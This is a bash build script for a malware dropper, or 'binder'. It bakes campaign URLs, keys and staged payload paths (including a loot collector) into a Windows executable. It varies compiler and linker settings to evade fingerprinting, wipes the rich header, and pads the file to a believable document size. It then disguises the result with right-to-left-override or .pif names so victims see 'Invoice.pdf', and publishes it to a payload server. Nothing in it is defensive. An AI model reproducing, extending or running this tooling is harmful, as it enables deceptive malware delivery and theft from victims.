#!/usr/bin/env bash
# build_binder.sh — fresh-compile a binder for the current build and package it.
#
#   build_binder.sh --type pdf --decoy <file> --name "Invoice.pdf" [--build <id>] [--pad N]
#
# Steps:
#   1. bake campaign values + current build paths into src/binder/binder_strings.cpp
#   2. per-type resources + ICON (llvm-rc — the exe is born with the icon)
#   3. clang-cl compile + link (no /guard:cf — mapped execution needs it gone)
#   4. wipe the rich header
#   5. append [decoy][padding][BinderMeta 560]
#   6. RTLO-rename to the display name
#   7. publish to /srv/payload/<build>/binders/
set -euo pipefail

# Mutual exclusion with rotate.sh — same lock file.
exec 8>/var/lock/rbh-rotate.lock
flock -n 8 || { echo "[!] rotation in progress, cannot build binder now"; exit 1; }

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
cd "$ROOT"

BUILD="build/linux"
OUT="out"
SYSROOT="${MSVC_SYSROOT:-/opt/msvc-sysroot/windows-msvc-sysroot}"
INC="$SYSROOT/include"
LIB="$SYSROOT/lib/x86_64-unknown-windows-msvc"
TRIPLE="x86_64-pc-windows-msvc"

TYPE="pdf"; DECOY=""; NAME=""; PAD=""; BUILD_ID=""; FETCH=0; PLAIN=0; EXT="exe"
while [[ $# -gt 0 ]]; do
    case "$1" in
        --type) TYPE="$2"; shift 2;;
        --decoy) DECOY="$2"; shift 2;;
        --name) NAME="$2"; shift 2;;
        --build) BUILD_ID="$2"; shift 2;;
        --pad) PAD="$2"; shift 2;;
        --fetch) FETCH=1; shift;;
        --plain) PLAIN=1; shift;;
        --ext) EXT="$2"; shift 2;;
        *) echo "[!] unknown arg $1" >&2; exit 1;;
    esac
done

[[ -f "$DECOY" ]] || { echo "[!] decoy not found: $DECOY" >&2; exit 1; }
[[ "$NAME" == *.* ]] || { echo "[!] --name needs a fake extension, e.g. Invoice.pdf" >&2; exit 1; }

# Current build id from the live manifest (or explicit).
if [[ -z "$BUILD_ID" ]]; then
    BUILD_ID="$(grep '^build=' /srv/payload/manifest.txt | cut -d= -f2)"
fi
[[ "$BUILD_ID" =~ ^rbh-[0-9]{8}-[0-9]{4}$ ]] || { echo "[!] bad build id: $BUILD_ID" >&2; exit 1; }

# shellcheck disable=SC1090
source config/campaign.conf

# Fetch mode: the decoy lives on the pull server and the PE carries no
# document bytes at all - the bridge downloads it through the same key gate
# as stage 1. Publishing it here keeps the panel flow unchanged.
DECOY_PATH_ARG=()
if [[ "$FETCH" == "1" ]]; then
    DECOY_BASE="$(basename "$DECOY")"
    mkdir -p "/srv/payload/$BUILD_ID/decoys"
    cp -f "$DECOY" "/srv/payload/$BUILD_ID/decoys/$DECOY_BASE"
    DECOY_PATH_ARG=(--decoy-path "/$BUILD_ID/decoys/$DECOY_BASE")
fi

# 1. Bake campaign values + current build paths into the binder blobs.
python3 tools/set_strings.py --cpp src/binder/binder_strings.cpp \
    --base "$BASE_URL" --key "$KEY" --launch "$(grep '^launch=' /srv/payload/manifest.txt | cut -d= -f2)" \
    --stage1-path "/$BUILD_ID/stage1.bin" \
    --stage2-path "/$BUILD_ID/stage2.bin" \
    --host-path "/$BUILD_ID/host.exe" \
    --dll-path "/$BUILD_ID/payload.dll" \
    --loot-path "/$BUILD_ID/collector.exe" \
    --loot-helper "" \
    --build-id "$BUILD_ID" "${DECOY_PATH_ARG[@]}"

# 2-3. Resources + compile + link.
python3 tools/gen_build_resources.py --type "$TYPE"
export INCLUDE="$INC" LIB="$LIB"
# Codegen varies per build: identical machine code for every binder of a
# type is a stable fingerprint; one of two optimization levels each time.
if (( RANDOM % 2 )); then OPT_FLAG="/O1"; else OPT_FLAG="/O2"; fi
CFLAGS=(--target="$TRIPLE" /nologo /W4 /permissive- "$OPT_FLAG" /MT /GS /Gy /EHsc
    /Zc:inline /Zc:strictStrings /Zc:throwingNew
    /D"_CRT_SECURE_NO_WARNINGS" /D"_WINSOCK_DEPRECATED_NO_WARNINGS"
    /D"NOMINMAX" /D"_WIN32_WINNT=0x0A00" /D"WIN32_LEAN_AND_MEAN"
    /D"_ALLOW_COMPILER_AND_STL_VERSION_MISMATCH"
    /I"$INC" /I"$INC/c++/msvcstl" /I"src/common" /I"src/binder")

mkdir -p "$BUILD/binder" "$OUT/binders"
clang-cl "${CFLAGS[@]}" /c "src/binder/binder_main.cpp" /Fo"$BUILD/binder/binder_main.obj"
clang-cl "${CFLAGS[@]}" /c "src/binder/binder_strings.cpp" /Fo"$BUILD/binder/binder_strings.obj"
llvm-rc /I "$INC" /FO "$BUILD/binder/binder.res" build/version_generated.rc

# The binder calls into manually mapped memory — /guard:cf must stay absent
# (a guarded indirect call into unregistered memory fast-fails the process).
# No /BREPRO: a zeroed timestamp and reproducible layout make every build
# byte-identical up to the overlay. Real timestamp + varied layout instead.
STACK_RESERVE=$(( 0x100000 + (RANDOM % 16) * 0x20000 ))
HEAP_RESERVE=$(( 0x100000 + (RANDOM % 8) * 0x20000 ))
if (( RANDOM % 2 )); then ICF_FLAG="/OPT:ICF"; else ICF_FLAG="/OPT:NOICF"; fi
lld-link /SUBSYSTEM:WINDOWS,6.00 /ENTRY:wWinMainCRTStartup /DYNAMICBASE /NXCOMPAT \
    /INCREMENTAL:NO /OPT:REF "$ICF_FLAG" \
    /STACK:$STACK_RESERVE,$(( 0x4000 + (RANDOM % 4) * 0x1000 )) \
    /HEAP:$HEAP_RESERVE,$(( 0x1000 + (RANDOM % 4) * 0x1000 )) \
    /DELAYLOAD:winhttp.dll /DELAYLOAD:shell32.dll \
    /OUT:"$OUT/binders/bridge_$BUILD_ID.exe" \
    "$BUILD/binder/binder_main.obj" "$BUILD/binder/binder_strings.obj" \
    "$BUILD/binder/binder.res" winhttp.lib shell32.lib delayimp.lib kernel32.lib

# 4. Rich header wipe.
python3 tools/wipe_rich.py "$OUT/binders/bridge_$BUILD_ID.exe"

# 5. Decoy + padding + meta.
# Per-type size profiles keep the file heft plausible for the decoy story.
case "$TYPE" in
    pdf)  DEFAULT_PAD=256000;; docx) DEFAULT_PAD=307200;;
    xlsx) DEFAULT_PAD=307200;; pptx) DEFAULT_PAD=512000;;
    png)  DEFAULT_PAD=204800;;
    mp4)  DEFAULT_PAD=409600;;
    xml|ppt) DEFAULT_PAD=204800;;
    exe|scr) DEFAULT_PAD=0;;
esac
if [[ -z "$PAD" ]]; then
    DECOY_SIZE=$(stat -c %s "$DECOY")
    BRIDGE_SIZE=$(stat -c %s "$OUT/binders/bridge_$BUILD_ID.exe")
    if [[ "$FETCH" == "1" ]]; then
        # Fetch mode: the file has no document inside, so aim the total at the
        # decoy's own size - the delivered file then looks exactly as big as
        # the document it claims to be. Clamped at 0 when the bridge is bigger.
        if (( DECOY_SIZE > BRIDGE_SIZE + 560 )); then
            PAD=$(( DECOY_SIZE - BRIDGE_SIZE - 560 ))
        else
            PAD=0
        fi
    else
        # Embedded mode: bridge + decoy already outweigh the document, so the
        # per-type profile is the closest plausible size.
        PAD=$(( DEFAULT_PAD + (RANDOM % 8) * 4096 ))
    fi
fi
if [[ "$FETCH" == "1" ]]; then
    python3 tools/append_binder_meta.py \
        --bridge "$OUT/binders/bridge_$BUILD_ID.exe" \
        --name "$DECOY_BASE" --pad "$PAD" \
        --out "$OUT/binders/binder_$BUILD_ID.exe"
else
    python3 tools/append_binder_meta.py \
        --bridge "$OUT/binders/bridge_$BUILD_ID.exe" \
        --decoy "$DECOY" --pad "$PAD" \
        --out "$OUT/binders/binder_$BUILD_ID.exe"
fi

# 6. RTLO rename + publish.
mkdir -p "/srv/payload/$BUILD_ID/binders"
RTLO_ARGS=()
[[ "$PLAIN" == "1" ]] && RTLO_ARGS=(--plain)
if [[ "$EXT" == "pif" ]]; then
    # .pif is always hidden by Explorer and executes the PE directly - no
    # RTLO needed, "Invoice.pdf" is what the victim sees.
    cp -f "$OUT/binders/binder_$BUILD_ID.exe" "$OUT/binders/$NAME.pif"
    rm -f "$OUT/binders/binder_$BUILD_ID.exe"
else
python3 tools/rtlo_name.py --move ${RTLO_ARGS[@]} \
    --file "$OUT/binders/binder_$BUILD_ID.exe" \
    --name "$NAME"
fi

# Publish: the renamed file sits in out/binders after the move — push it to
# the build's public binders dir where the panel and nginx serve it from.
# Publish exactly the file this run produced.
if [[ "$EXT" == "pif" ]]; then
    FINAL="$NAME.pif"
else
    FINAL="$(python3 tools/rtlo_name.py --print-name ${RTLO_ARGS[@]} --name "$NAME" )"
fi
if [[ ! -f "$OUT/binders/$FINAL" ]]; then
    echo "[!] packaging failed - expected $FINAL after RTLO rename" >&2
    exit 1
fi
cp -f "$OUT/binders/$FINAL" "/srv/payload/$BUILD_ID/binders/"

RENDERED="$NAME"
if [[ "$EXT" != "pif" ]]; then
    RENDERED="$(python3 tools/rtlo_name.py --render-only ${RTLO_ARGS[@]} --name "$NAME"  2>/dev/null || true)"
fi

echo "[+] binder published: /srv/payload/$BUILD_ID/binders/$FINAL"
echo "    renders as: $RENDERED"
stat -c '    %n: %s bytes' "/srv/payload/$BUILD_ID/binders/$FINAL"
